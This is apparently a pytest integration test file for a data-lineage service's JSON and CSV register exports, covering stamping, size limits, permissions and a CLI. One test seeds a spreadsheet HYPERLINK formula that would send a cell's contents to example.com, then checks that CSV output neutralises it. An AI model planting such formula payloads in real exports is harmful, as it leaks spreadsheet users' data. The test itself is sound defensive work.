"""M14 step 5: exports of the consumer and transfer registers, as stamped files under their own grant."""

import csv
from importlib.metadata import version
import io
import json

import pytest

from glineage import exports, query
from glineage.models import Instant
from test_m1_service import END, token
from test_m2_service import ISSUE
from test_m3_service import NAMESPACE, data, event, ingest, output
from test_m10_read_apis import validate
from test_m14_consumers import ARCHIVE, AUDIT, CONSUMERS, column_lineage, configure_transit, service, source
from test_m14_filtered_reads import BILLING, CUSTOMER, ORDER, PROVIDER, agree, observe_graph, read
from test_m14_transfers import TRANSFERS, boundary_flows


pytestmark = pytest.mark.integration
EXPORT_CONSUMERS = "/api/v1/exports/consumers"
EXPORT_TRANSFERS = "/api/v1/exports/transfers"
STAMP = ("register", "serviceVersion", "exportedAt")
FORMULA = '=HYPERLINK("https://example.com/?q="&A1)'
DATASET = {"namespace": NAMESPACE, "name": CUSTOMER, "at": END}
_ = service


def download(service, path, expect=200, actor="exporter", **params):
    service.advance()
    response = service.request("GET", path, actor, params=params)
    assert response.status_code == expect, response.text
    return response


def joined(service, path, monkeypatch, **params):
    """A register's pages, one row a page, joined into one document."""
    with monkeypatch.context() as patch:
        patch.setattr(query, "_PAGE_SIZE", 1)
        first = read(service, path, **params)
        document, cursor = {key: value for key, value in first.items() if key != "cursor"}, first.get("cursor")
        while cursor:
            page = read(service, path, **params, cursor=cursor)
            document["items"] += page["items"]
            cursor = page.get("cursor")
    return document


def rows(response):
    return list(csv.DictReader(io.StringIO(response.text)))


def customer_register(service):
    """Billing and reporting read the customer table, an agreement names the audit job, whose purpose a spreadsheet
    would run, and relays reach the archive only by inference."""
    configure_transit(service)
    observe_graph(service)
    agree(service, "audit-customers", AUDIT, [CUSTOMER], purpose=FORMULA)
    ingest(service, event("10:40", job="relay-a", inputs=[data(CUSTOMER)], outputs=[
        output("loose", delivery="spare", pair=column_lineage([], [source(CUSTOMER, "id")]))]))
    ingest(service, event("11:10", job="relay-b", inputs=[data("loose", delivery="spare")], outputs=[
        output("archive.csv", delivery="kept", pair=column_lineage([("key", [source("loose", "id")])]))]))
    service.advance()
    return read(service, CONSUMERS, **DATASET)


def test_the_json_export_is_the_register_s_pages_joined_and_stamped(service, monkeypatch, openapi_contract):
    register = customer_register(service)
    response = download(service, EXPORT_CONSUMERS, format="json", **DATASET)
    exported = response.json()
    validate(openapi_contract, EXPORT_CONSUMERS, exported)
    assert {key: value for key, value in exported.items() if key not in STAMP} == joined(
        service, CONSUMERS, monkeypatch, **DATASET)
    assert len(exported["items"]) == register["count"] >= 3 and exported["inferred"] == register["inferred"] != []
    assert (exported["register"], exported["serviceVersion"]) == ("consumers", version("glineage"))
    Instant.parse(exported["exportedAt"])
    assert response.headers["content-type"] == "application/json"
    assert response.headers["content-disposition"] == (
        f'attachment; filename="glineage-consumers-dataset_{NAMESPACE}_{CUSTOMER}-checkpoint-'
        f'{exported["checkpoint"]}.json"')
    assert response.headers["cache-control"] == "no-store"


def test_the_csv_export_has_a_stamped_row_for_each_register_row_then_each_inferred_edge(service):
    register = customer_register(service)
    response = download(service, EXPORT_CONSUMERS, format="csv", **DATASET)
    assert response.headers["content-type"] == "text/csv; charset=utf-8"
    assert response.headers["content-disposition"].endswith(f'-checkpoint-{register["checkpoint"]}.csv"')
    assert response.text.splitlines()[0] == ",".join(exports.CONSUMER_COLUMNS)
    exported = rows(response)
    assert {(row["checkpoint"], row["at"], row["since"], row["subject"]) for row in exported} == {
        (str(register["checkpoint"]), register["at"], register["since"], f"dataset {NAMESPACE} / {CUSTOMER}")}
    assert [(row["consumerId"], row["evidence"]) for row in exported] == [
        *((item["edge"]["consumerId"], item["evidence"]) for item in register["items"]),
        *((item["edge"]["consumerId"], "inferred") for item in register["inferred"])]
    billing = next(item for item in register["items"] if item["edge"]["consumerId"] == BILLING)
    row = next(row for row in exported if row["consumerId"] == BILLING)
    assert (row["providerId"], row["namespace"], row["name"], row["agreementId"]) == (PROVIDER, NAMESPACE, CUSTOMER, "")
    assert (row["firstEventTime"], row["lastEventTime"]) == (billing["movement"]["firstEventTime"],
                                                             billing["movement"]["lastEventTime"])
    assert (row["observations"], row["deliveries"], row["coverage"], row["coverageReasonCode"]) == (
        str(billing["movement"]["observations"]), str(billing["movement"]["cadence"]["deliveries"]), "unobserved",
        "no_matching_scope")
    inferred = next(row for row in exported if row["evidence"] == "inferred")
    assert (inferred["consumerId"], inferred["transitEndpointIds"]) == (ARCHIVE, "app://relay-a; app://relay-b")
    assert inferred["lastEventTime"] == "2026-11-23T11:10:00Z"


def test_text_a_spreadsheet_would_run_is_prefixed_in_csv_and_left_alone_in_json(service):
    customer_register(service)
    audit = next(row for row in rows(download(service, EXPORT_CONSUMERS, format="csv", **DATASET))
                 if row["consumerId"] == AUDIT)
    assert (audit["purpose"], audit["agreementStatus"], audit["evidence"]) == ("'" + FORMULA, "active", "declared")
    exported = download(service, EXPORT_CONSUMERS, format="json", **DATASET).json()
    assert next(item for item in exported["items"] if item["edge"]["consumerId"] == AUDIT)["agreement"][
        "purpose"] == FORMULA
    for value, cell in (("=1+1", "'=1+1"), ("+1", "'+1"), ("-1", "'-1"), ("@SUM(A1)", "'@SUM(A1)"), ("\tx", "'\tx"),
                        ("\rx", "'\rx"), ("plain", "plain"), ("a=b", "a=b"), (-5, "-5"), (2.5, "2.5"), (None, ""),
                        (True, "true")):
        assert exports.safe(value) == cell


def test_an_export_larger_than_the_limit_is_refused(service, monkeypatch):
    register = customer_register(service)
    total = register["count"] + len(register["inferred"])
    monkeypatch.setattr(exports, "EXPORT_LIMIT", total)
    assert len(rows(download(service, EXPORT_CONSUMERS, format="csv", **DATASET))) == total
    # The inferred edges count, so one fewer refuses the export.
    monkeypatch.setattr(exports, "EXPORT_LIMIT", total - 1)
    refused = download(service, EXPORT_CONSUMERS, 422, format="json", **DATASET).json()
    assert refused["code"] == "export_too_large" and f"holds {total} rows, more than an export's {total - 1}" in \
        refused["message"]
    monkeypatch.setattr(exports, "EXPORT_LIMIT", register["count"] - 1)
    assert f"holds {register['count']} rows" in download(service, EXPORT_CONSUMERS, 422, format="csv",
                                                         **DATASET).json()["message"]


@pytest.mark.parametrize("path, register, params", [
    (EXPORT_CONSUMERS, CONSUMERS, {"namespace": NAMESPACE, "name": CUSTOMER}), (EXPORT_TRANSFERS, TRANSFERS, {})])
def test_the_export_grant_is_refused_to_a_reader_who_may_still_page_through_the_register(service, path, register,
                                                                                         params):
    observe_graph(service)
    for file_format in exports.FORMATS:
        refused = download(service, path, 403, actor="reader", format=file_format, **params).json()
        assert refused["code"] == "forbidden"
    read(service, register, **params)
    assert download(service, path, format="csv", **params).text.splitlines()[0].startswith("checkpoint,at,since,")


def test_an_export_needs_a_known_format(service):
    observe_graph(service)
    for params in ({}, {"format": "xlsx"}):
        assert download(service, EXPORT_CONSUMERS, 422, namespace=NAMESPACE, name=CUSTOMER,
                        **params).json()["code"] == "invalid_request"
        assert download(service, EXPORT_TRANSFERS, 422, **params).json()["code"] == "invalid_request"
    # A subject is checked as the register checks it.
    assert download(service, EXPORT_CONSUMERS, 422, format="csv", namespace=NAMESPACE).json()["code"] == \
        "invalid_subject"
    assert download(service, EXPORT_CONSUMERS, 404, format="csv", namespace=NAMESPACE, name="absent").json()[
        "code"] == "dataset_not_found"


def test_the_transfer_export_names_each_transfer_s_report_and_authority(service, monkeypatch, openapi_contract):
    boundary_flows(service)
    issued = service.request("POST", ISSUE, "issuer", json={"reportEnd": "2026-11-23T11:00:00Z"})
    assert issued.status_code == 201, issued.text
    exported = download(service, EXPORT_TRANSFERS, format="json", at=END).json()
    validate(openapi_contract, EXPORT_TRANSFERS, exported)
    assert exported["register"] == "transfers"
    assert {key: value for key, value in exported.items() if key not in STAMP} == joined(
        service, TRANSFERS, monkeypatch, at=END)
    response = download(service, EXPORT_TRANSFERS, format="csv", at=END, direction="outbound")
    assert response.headers["content-disposition"] == (
        f'attachment; filename="glineage-transfers-outbound-checkpoint-{exported["checkpoint"]}.csv"')
    assert response.text.splitlines()[0] == ",".join(exports.TRANSFER_COLUMNS)
    acme, archive, partner = rows(response)
    assert [(row["direction"], row["counterpartyName"], row["name"]) for row in (acme, archive, partner)] == [
        ("outbound", "Acme Bank", CUSTOMER), ("outbound", "Vault Ltd", ORDER), ("outbound", "Partner Co", ORDER)]
    assert (acme["classification"], acme["agreementId"], acme["primaryFinding"]) == ("confidential", "",
                                                                                     "undeclared_flow")
    assert (acme["reportId"], acme["reportEnd"]) == (issued.json()["reportId"], "2026-11-23T11:00:00Z")
    assert (partner["agreementId"], partner["agreementStatus"], partner["purpose"]) == ("partner-orders", "active",
                                                                                        "fulfilment")
    assert partner["contractReferences"] == ("custom dsa-7 2026-03 by_reference https://example.com/agreements/dsa-7; "
                                             "GLINEAGE-TEST crm-orders 1.0.0 current")
    # Four transfers in all, three of them outbound.
    monkeypatch.setattr(exports, "EXPORT_LIMIT", 3)
    assert download(service, EXPORT_TRANSFERS, 422, format="csv", at=END).json()["code"] == "export_too_large"
    assert len(rows(download(service, EXPORT_TRANSFERS, format="csv", at=END, direction="outbound"))) == 3


def test_the_cli_writes_an_export_to_a_file_or_standard_output(service, monkeypatch, capsys, tmp_path):
    from glineage import cli

    boundary_flows(service)

    def request(url, bearer, method, path, raw, wait, *, local_auth, read=json.load):
        response = service.client.request(method, path, headers={"Authorization": f"Bearer {bearer}"})
        if read is json.load or response.status_code != 200:
            return response.status_code, response.json()
        return response.status_code, response.content

    monkeypatch.setattr(cli, "_call", request)
    monkeypatch.setenv("GLINEAGE_TOKEN", token("exporter"))
    target = tmp_path / "transfers.csv"
    assert cli.main(["transfers", "--at", END, "--export", "csv", "--output", str(target)]) == 0
    assert target.read_bytes() == download(service, EXPORT_TRANSFERS, format="csv", at=END).content
    assert capsys.readouterr().out == f"Wrote {target.stat().st_size} bytes to {target}\n"
    assert cli.main(["consumers", "--namespace", NAMESPACE, "--name", ORDER, "--at", END, "--export", "json"]) == 0
    printed = json.loads(capsys.readouterr().out)
    assert printed["register"] == "consumers" and printed["subject"]["dataset"]["name"] == ORDER
    assert cli.main(["transfers", "--export", "csv", "--cursor", "abc"]) == 1
    assert "takes no --cursor" in capsys.readouterr().err
    monkeypatch.setenv("GLINEAGE_TOKEN", token("reader"))
    assert cli.main(["transfers", "--export", "json"]) == 1
    assert json.loads(capsys.readouterr().err)["code"] == "forbidden"
